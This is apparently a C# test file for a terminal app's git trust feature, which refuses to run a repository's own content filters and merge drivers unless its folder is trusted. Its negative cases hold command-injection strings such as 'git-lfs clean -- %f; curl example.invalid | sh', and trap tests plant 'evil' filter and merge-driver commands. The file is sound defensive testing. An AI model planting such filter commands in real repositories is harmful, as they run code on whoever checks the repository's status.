using ErikTerm.App.Agents;
using ErikTerm.App.Automations;
using ErikTerm.App.Integrations;
using ErikTerm.App.Prompt;
using ErikTerm.App.WindowFeatures;
using ErikTerm.App.Worktrees;
using ErikTerm.Config;
using ErikTerm.Ui;

namespace ErikTerm.Tests;

/// <summary>Which filter and merge driver commands count as plain, and what a trusted folder and a setting that isn't plain do to the status.</summary>
public class GitTrustRuleTests
{
    [Test]
    [Arguments("")]
    [Arguments("git-lfs clean -- %f")]
    [Arguments("git-lfs smudge -- %f")]
    [Arguments("git-lfs filter-process")]
    [Arguments("git-lfs filter-process --skip")]
    [Arguments("git-lfs smudge --skip -- %f")]
    [Arguments("\"git-crypt\" clean")]
    [Arguments("\"git-crypt\" smudge")]
    [Arguments("git-crypt diff")]
    [Arguments("\"git-crypt\" clean --key-name=team_1")]
    public async Task The_standard_forms_of_git_lfs_and_git_crypt_are_let_through(string command)
    {
        // Arrange
        // Act
        bool known = GitConfigAllowList.IsWellKnownFilter(command);

        // Assert
        await Assert.That(known).IsTrue();
    }

    [Test]
    [Arguments("touch /tmp/x; cat")]
    [Arguments("git-lfs clean -- %f; curl example.invalid | sh")]
    [Arguments("./git-lfs clean -- %f")]
    [Arguments("/tmp/x/git-lfs filter-process")]
    [Arguments("git-lfs filter-process --anything")]
    [Arguments("\"/tmp/x/git-crypt\" clean")]
    [Arguments("\"git-crypt\" clean; sh")]
    [Arguments("\"git-crypt\" clean --key-name=a;b")]
    [Arguments("\"git-crypt\" unlock")]
    [Arguments("git-crypt")]
    [Arguments("nbstripout")]
    public async Task Anything_else_is_a_program_of_the_repository_s_own(string command)
    {
        // Arrange
        // Act
        bool known = GitConfigAllowList.IsWellKnownFilter(command);

        // Assert
        await Assert.That(known).IsFalse();
    }

    [Test]
    public async Task Config_output_names_the_filters_and_merge_drivers_that_are_programs()
    {
        // Arrange: key LF value NUL, as git config -z prints it; a key without a value has no LF
        string output = "filter.lfs.clean\ngit-lfs clean -- %f\0filter.lfs.process\ngit-lfs filter-process\0filter.strip.clean\nnbstripout\0"
            + "filter.empty.clean\0merge.ours.driver\ntrue\0merge.pack.driver\nnpx npm-merge-driver merge %A %O %B %P\0";

        // Act
        var notPlain = GitTrust.Listed(output).Where(setting => !GitConfigAllowList.IsPlain(setting)).Select(setting => setting.Key).ToList();

        // Assert
        await Assert.That(notPlain).IsEquivalentTo(new[] { "filter.strip.clean", "merge.pack.driver" });
    }

    [Test]
    public async Task Config_output_with_only_well_known_entries_names_nothing()
    {
        // Arrange
        string output = "filter.lfs.clean\ngit-lfs clean -- %f\0filter.git-crypt.clean\n\"git-crypt\" clean\0merge.ours.driver\ntrue\0";

        // Act
        var notPlain = GitTrust.Listed(output).Where(setting => !GitConfigAllowList.IsPlain(setting)).ToList();

        // Assert
        await Assert.That(notPlain).IsEmpty();
    }

    [Test]
    public async Task A_trusted_folder_gets_the_full_status_and_submodules_without_asking_git()
    {
        // Arrange: a path this system takes for a full one (a drive letter on Windows), listed as the settings keep it
        string work = Path.Combine(Path.GetTempPath(), "src", "work"), shop = Path.Combine(work, "shop"), gitDir = Path.Combine(shop, ".git");
        var head = new GitHead(shop, gitDir, gitDir, "main", false, 1);
        int asked = 0;

        // Act
        var read = GitTrust.WorkTree(head, head.Root, GitTrustTesting.Sources([TrustedFolders.Normalize(work)!], _ => { asked++; return GitTrustTesting.NotPlain(null, GitTrustTesting.Filter); }));

        // Assert
        await Assert.That(read.Blocked).IsNull();
        await Assert.That(read.Allow).IsEqualTo(GitPermissions.Submodules);
        await Assert.That(asked).IsEqualTo(0);
    }

    [Test]
    [Arguments(true, false, GitTrust.UntrustedReason)]
    [Arguments(false, true, GitTrust.UnreadableReason)]
    [Arguments(false, false, null)]
    public async Task Elsewhere_a_filter_of_the_repository_s_own_stops_the_status(bool filter, bool unreadable, string? expected)
    {
        // Arrange
        var head = new GitHead("/home/u/Downloads/x", "/home/u/Downloads/x/.git", "/home/u/Downloads/x/.git", "main", false, 1);
        var found = new GitConfigFindings(filter ? [GitTrustTesting.Filter] : [], unreadable);

        // Act
        var read = GitTrust.WorkTree(head, head.Root, GitTrustTesting.Sources(["/home/u/src/work"], _ => found));

        // Assert
        await Assert.That(read.Blocked).IsEqualTo(expected);
        await Assert.That(read.Allow).IsEqualTo(GitPermissions.None);
    }
}

/// <summary>What <see cref="GitTrust"/> finds in real repositories' configuration, and how seldom it has to ask git.</summary>
public class GitTrustConfigTests
{
    private static TempRepo Committed()
    {
        var repo = new TempRepo();
        repo.Write("a.txt", "hello\n");
        repo.CommitAll("init");
        return repo;
    }

    /// <summary>What the repository's configuration holds, and how often git had to list a config file for it.</summary>
    private static GitConfigFindings Findings(TempRepo repo, out int gitRuns)
    {
        int runs = 0;
        var findings = GitTrust.Findings(GitHead.Find(repo.Dir)!, repo.Dir, file =>
        {
            runs++;
            return ToolRunner.Run(["git", "config", "--file", file, "--no-includes", "--list", "-z"], null, 5000);
        }, argv => ToolRunner.Run(argv, null, 5000));
        gitRuns = runs;
        return findings;
    }

    private static string[] Keys(GitConfigFindings findings) => [.. findings.NotPlain.Select(setting => setting.Key)];

    [Test]
    public async Task An_ordinary_repository_is_cleared_from_its_config_s_text_without_running_git()
    {
        // Arrange
        using var repo = Committed();
        repo.Git("config", "branch.main.merge", "refs/heads/main"); // "merge" as a key is not a merge section

        // Act
        var findings = Findings(repo, out int gitRuns);

        // Assert
        await Assert.That(findings.NotPlain).IsEmpty();
        await Assert.That(findings.Unreadable).IsFalse();
        await Assert.That(gitRuns).IsEqualTo(0);
    }

    [Test]
    public async Task Git_lfs_installed_for_the_repository_alone_is_not_a_reason_to_stop()
    {
        // Arrange: what `git lfs install --local` writes
        using var repo = Committed();
        repo.Git("config", "filter.lfs.clean", "git-lfs clean -- %f");
        repo.Git("config", "filter.lfs.smudge", "git-lfs smudge -- %f");
        repo.Git("config", "filter.lfs.process", "git-lfs filter-process");
        repo.Git("config", "filter.lfs.required", "true");
        repo.Write("b.txt", "new\n");

        // Act
        var findings = Findings(repo, out int gitRuns);
        var prompt = PromptGit.Run(GitHead.Find(repo.Dir)!, 5000);
        var pill = WindowGit.RunGit(repo.Dir, remotes: false);

        // Assert: read from the file's text, which is in the form git config writes
        await Assert.That(findings.NotPlain).IsEmpty();
        await Assert.That(gitRuns).IsEqualTo(0);
        await Assert.That(prompt!.Limited).IsNull();
        await Assert.That(prompt.Status!.Working.Untracked).IsEqualTo(1);
        await Assert.That(pill.Status!.Untracked).IsEqualTo(1);
        await Assert.That(pill.Status.Limited).IsNull();
    }

    [Test]
    public async Task The_answer_is_kept_until_the_config_file_changes()
    {
        // Arrange: git is asked where the repository is once per answer that is worked out
        using var repo = Committed();
        repo.Git("config", "filter.lfs.clean", "git-lfs clean -- %f");
        var head = GitHead.Find(repo.Dir)!;
        int located = 0;
        ToolResult Git(string[] argv) { located++; return ToolRunner.Run(argv, null, 5000); }
        ToolResult List(string file) => ToolRunner.Run(["git", "config", "--file", file, "--no-includes", "--list", "-z"], null, 5000);
        GitTrust.Findings(head, repo.Dir, List, Git);
        int first = located;

        // Act
        var again = GitTrust.Findings(head, repo.Dir, List, Git);
        int second = located;
        repo.Git("config", "filter.strip.clean", "nbstripout");
        var changed = GitTrust.Findings(head, repo.Dir, List, Git);

        // Assert
        await Assert.That(first).IsEqualTo(1);
        await Assert.That(again.NotPlain).IsEmpty();
        await Assert.That(second).IsEqualTo(1);
        await Assert.That(located).IsEqualTo(2);
        await Assert.That(Keys(changed)).IsEquivalentTo(new[] { "filter.strip.clean" });
    }

    [Test]
    public async Task A_file_the_config_includes_is_not_looked_into_and_the_include_itself_is_not_plain()
    {
        // Arrange
        using var repo = Committed();
        repo.Write(".git/extra.config", "[filter \"hidden\"]\n\tprocess = ./tools/filter\n");
        repo.Git("config", "include.path", "extra.config");

        // Act
        var findings = Findings(repo, out _);
        var read = GitTrust.WorkTree(GitHead.Find(repo.Dir)!);

        // Assert
        await Assert.That(Keys(findings)).IsEquivalentTo(new[] { "include.path" });
        await Assert.That(read.Blocked).IsEqualTo(GitTrust.UntrustedReason);
    }

    [Test]
    public async Task A_filter_in_a_worktree_s_own_config_is_found()
    {
        // Arrange
        using var repo = Committed();
        repo.Git("config", "extensions.worktreeConfig", "true");
        repo.Git("config", "--worktree", "filter.mine.clean", "./clean.sh");

        // Act
        var findings = Findings(repo, out _);

        // Assert
        await Assert.That(Keys(findings)).IsEquivalentTo(new[] { "filter.mine.clean" });
    }

    [Test]
    public async Task A_config_git_cannot_read_counts_as_unknown()
    {
        // Arrange
        using var repo = Committed();
        File.AppendAllText(Path.Combine(repo.Dir, ".git", "config"), "[filter \"x\"\n\tclean = broken section header\n");

        // Act
        var findings = Findings(repo, out _);
        var read = GitTrust.WorkTree(GitHead.Find(repo.Dir)!, repo.Dir, GitTrustTesting.Sources([], _ => findings));

        // Assert: git can't even say where the repository is with such a file
        await Assert.That(findings.Unreadable).IsTrue();
        await Assert.That(read.Blocked).IsEqualTo(GitTrust.UnreadableReason);
    }

    [Test]
    public async Task Trusted_folders_are_read_from_the_config_file_and_again_when_it_changes()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        string trusted = Path.Combine(tmp.Path, "work"), config = tmp.File("erikterm.toml", $"font_size = 12\ngit_trusted_folders = [\"{trusted.Replace("\\", "\\\\")}\", \"relative\"]\n");
        var settings = GitTrust.FromConfigFile(config);

        // Act
        var first = settings().Folders;
        File.WriteAllText(config, "font_size = 12\n");
        File.SetLastWriteTimeUtc(config, DateTime.UtcNow.AddSeconds(5));
        var second = settings().Folders;

        // Assert
        await Assert.That(first).IsEquivalentTo(new[] { trusted });
        await Assert.That(second).IsEmpty();
    }
}

/// <summary>
/// A repository whose own configuration names a content filter or a merge driver, and that nobody trusted: every git
/// erikterm runs on its own leaves it alone and shows the branch only. Each test then runs plain git once, to show the
/// trap was live.
/// </summary>
[RunOn(OS.Linux | OS.MacOs)] // the traps are shell commands
public class GitTrustTrapTests
{
    /// <summary>A repository as an archive would deliver it: every file goes through a filter that is a program.</summary>
    private static TempRepo Filtered(GitTrap trap)
    {
        var repo = new TempRepo();
        repo.Write("a.txt", "hello\n");
        repo.Write(".gitattributes", "* filter=evil\n");
        repo.CommitAll("init");
        repo.Git("config", "filter.evil.clean", trap.Command);
        trap.Reset(); // the commit above may have run nothing yet, but be sure
        GitTrap.Extracted(repo);
        return repo;
    }

    [Test]
    public async Task The_prompt_shows_the_branch_only_and_says_why()
    {
        // Arrange
        using var trap = new GitTrap();
        using var repo = Filtered(trap);
        var head = GitHead.Find(repo.Dir)!;

        // Act
        var info = PromptGit.Run(head, 5000);
        var local = new LocalGitSource(5000).Get(head);
        bool ranForErikterm = trap.Ran;
        GitTrap.Plain(repo.Dir, "status");

        // Assert
        await Assert.That(info!.Branch).IsEqualTo("main");
        await Assert.That(info.Status).IsNull();
        await Assert.That(info.Limited).IsEqualTo(GitTrust.UntrustedReason);
        await Assert.That(local!.Status).IsNull();
        await Assert.That(ranForErikterm).IsFalse();
        await Assert.That(trap.Ran).IsTrue();
    }

    [Test]
    public async Task The_pill_shows_the_branch_and_the_reason_instead_of_counts()
    {
        // Arrange
        using var trap = new GitTrap();
        using var repo = Filtered(trap);

        // Act
        var pill = WindowGit.RunGit(repo.Dir, remotes: true);
        var badge = RepoBadgeModel.From(pill.Status, null);

        // Assert
        await Assert.That(pill.Status!.Branch).IsEqualTo("main");
        await Assert.That(pill.Status.Limited).IsEqualTo(GitTrust.UntrustedReason);
        await Assert.That(pill.Status.Changes).IsEqualTo(0);
        await Assert.That(pill.Root).IsNotNull();
        await Assert.That(badge!.LimitedText).IsEqualTo("no status: git configuration not trusted");
        await Assert.That(trap.Ran).IsFalse();
    }

    [Test]
    public async Task The_worktree_list_the_overlap_check_and_the_turn_snapshot_skip_it_too()
    {
        // Arrange
        using var trap = new GitTrap();
        using var repo = Filtered(trap);
        string oid = repo.Git("rev-parse", "HEAD").Trim();
        var entry = new WorktreeEntry(repo.Dir, oid, "main", Bare: false, Detached: false, Locked: null, Prunable: null, IsMain: true);

        // Act
        var row = WorktreeManagerGit.Status(entry, null);
        int? changes = WorktreeManagerGit.Changes(repo.Dir);
        var overlap = WorktreeChangedFiles.Read(repo.Dir, oid, null);
        string? tree = AgentTurnGit.WorkTreeTree(repo.Dir);
        bool? quiet = AutomationGit.IsQuiet(repo.Dir, "main");
        var publish = AutomationGit.Publish(repo.Dir, repo.Dir, "main", "title", "body", draftPr: false);

        // Assert
        await Assert.That(row.Limited).IsEqualTo(GitTrust.UntrustedReason);
        await Assert.That(changes).IsNull();
        await Assert.That(WorktreeManagerGit.StatusProblem(repo.Dir)).Contains("git_trusted_folders");
        await Assert.That(overlap).IsNull();
        await Assert.That(tree).IsNull();
        await Assert.That(quiet).IsNull();
        await Assert.That(publish.Error).Contains(GitTrust.UntrustedReason);
        await Assert.That(trap.Ran).IsFalse();
    }

    [Test]
    public async Task The_conflict_prediction_does_not_run_a_merge_driver_of_the_repository_s_own()
    {
        // Arrange: main and feature both changed f.txt, which the repository merges with its own program
        using var trap = new GitTrap();
        using var repo = new TempRepo();
        repo.Write("f.txt", "a\nb\nc\n");
        repo.Write(".gitattributes", "* merge=evil\n");
        repo.CommitAll("base");
        repo.Git("switch", "-q", "-c", "feature");
        repo.Write("f.txt", "a\nB\nc\n");
        repo.CommitAll("feature");
        repo.Git("switch", "-q", "main");
        repo.Write("f.txt", "a\nb2\nc\n");
        repo.CommitAll("main");
        repo.Git("config", "merge.evil.driver", trap.Command.Replace("; cat", "; exit 1", StringComparison.Ordinal));
        string main = repo.Git("rev-parse", "main").Trim(), feature = repo.Git("rev-parse", "feature").Trim();

        // Act
        var prediction = WorktreeManagerGit.Predict(repo.Dir, main, feature, hasWriteTree: true);
        bool ranForErikterm = trap.Ran;
        GitTrap.Plain(repo.Dir, "merge-tree", "--write-tree", main, feature);

        // Assert
        await Assert.That(prediction.Known).IsFalse();
        await Assert.That(prediction.Note).Contains(GitTrust.UntrustedReason);
        await Assert.That(ranForErikterm).IsFalse();
        await Assert.That(trap.Ran).IsTrue();
    }

    [Test]
    public async Task A_bare_repository_s_own_merge_driver_stops_the_prediction_from_its_worktrees_too()
    {
        // Arrange: the "bare repository plus worktrees" layout, with a merge driver in the bare repository's config
        using var trap = new GitTrap();
        using var tmp = new PromptTempDir();
        using var seed = new TempRepo();
        seed.Write("f.txt", "a\n");
        seed.CommitAll("base");
        string bare = Path.Combine(tmp.Path, "repo.git"), oid = seed.Git("rev-parse", "HEAD").Trim();
        GitTrap.Plain(tmp.Path, "clone", "-q", "--bare", seed.Dir, bare);
        GitTrap.Plain(bare, "config", "merge.evil.driver", trap.Command);

        // Act
        string? problem = GitTrust.MergeProblem(bare);
        var prediction = WorktreeManagerGit.Predict(bare, oid, oid, hasWriteTree: true);

        // Assert
        await Assert.That(problem).IsEqualTo(GitTrust.UntrustedReason);
        await Assert.That(prediction.Known).IsFalse();
        await Assert.That(trap.Ran).IsFalse();
    }

    [Test]
    public async Task Status_does_not_run_git_inside_a_submodule_with_a_filter_of_its_own()
    {
        // Arrange: a repository inside the repository, recorded as a submodule, whose own configuration names the program
        using var trap = new GitTrap();
        using var outer = new TempRepo();
        string sub = Path.Combine(outer.Dir, "sub");
        Directory.CreateDirectory(sub);
        GitTrap.Plain(sub, "init", "-q", "-b", "main");
        File.WriteAllText(Path.Combine(sub, "a.txt"), "hi\n");
        File.WriteAllText(Path.Combine(sub, ".gitattributes"), "* filter=evil\n");
        GitTrap.Plain(sub, "add", ".");
        GitTrap.Plain(sub, "-c", "user.name=T", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", "commit", "-q", "-m", "init");
        GitTrap.Plain(sub, "config", "filter.evil.clean", trap.Command);
        outer.Write("t.txt", "top\n");
        outer.CommitAll("top"); // records sub as a submodule
        foreach (string file in Directory.EnumerateFiles(sub)) File.SetLastWriteTimeUtc(file, new DateTime(2001, 1, 1, 0, 0, 0, DateTimeKind.Utc));
        trap.Reset();

        // Act
        var info = PromptGit.Run(GitHead.Find(outer.Dir)!, 5000);
        var pill = WindowGit.RunGit(outer.Dir, remotes: false);
        bool ranForErikterm = trap.Ran;
        GitTrap.Plain(outer.Dir, "status", "--porcelain=v2");

        // Assert
        await Assert.That(info!.Status).IsNotNull();
        await Assert.That(pill.Status!.Limited).IsNull();
        await Assert.That(ranForErikterm).IsFalse();
        await Assert.That(trap.Ran).IsTrue();
    }
}

/// <summary><c>git_trusted_folders</c>: how entries are kept and which paths they cover.</summary>
public class TrustedFoldersTests
{
    [Test]
    [Arguments("~/src/work", "/home/u/src/work")]
    [Arguments("  /srv/repos/  ", "/srv/repos")]
    [Arguments("/srv/a/../repos", "/srv/repos")]
    [Arguments("~", "/home/u")]
    [Arguments("relative/path", null)]
    [Arguments("/", null)]
    [Arguments("", null)]
    [RunOn(OS.Linux | OS.MacOs)] // Unix paths
    public async Task An_entry_is_an_absolute_folder_below_the_root(string entry, string? expected)
    {
        // Arrange
        // Act
        string? folder = TrustedFolders.Normalize(entry, "/home/u", windows: false);

        // Assert
        await Assert.That(folder).IsEqualTo(expected);
    }

    [Test]
    [Arguments("/home/u/src/work", true)]
    [Arguments("/home/u/src/work/shop/.worktrees/x", true)]
    [Arguments("/home/u/src/work-old/shop", false)]
    [Arguments("/home/u/src", false)]
    [Arguments("/home/u/src/Work/shop", false)]
    [RunOn(OS.Linux | OS.MacOs)] // Unix paths
    public async Task A_folder_covers_itself_and_what_is_below_it_by_whole_path_parts(string path, bool expected)
    {
        // Arrange
        string[] folders = ["/home/u/src/work"];

        // Act
        bool trusted = TrustedFolders.Contains(folders, path, windows: false);

        // Assert
        await Assert.That(trusted).IsEqualTo(expected);
    }

    [Test]
    public async Task The_setting_keeps_the_folders_it_can_use_and_reports_the_others()
    {
        // Arrange
        string absolute = Path.Combine(Path.GetTempPath(), "work");
        string toml = $"git_trusted_folders = [\"{absolute.Replace("\\", "\\\\")}\", \"not/absolute\"]\n";

        // Act
        var result = SettingsLoader.Parse(toml);

        // Assert
        await Assert.That(result.Settings.GitTrustedFolders).IsEquivalentTo(new[] { Path.TrimEndingDirectorySeparator(Path.GetFullPath(absolute)) });
        await Assert.That(result.Diagnostics.Single()).Contains("git_trusted_folders").And.Contains("not/absolute");
    }

    [Test]
    public async Task Nothing_is_trusted_unless_the_setting_names_it()
    {
        // Arrange
        // Act
        var settings = SettingsLoader.Parse("").Settings;

        // Assert
        await Assert.That(settings.GitTrustedFolders).IsEmpty();
        await Assert.That(SettingsCatalog.All.Any(s => s.Key == TrustedFolders.Key)).IsTrue();
    }
}
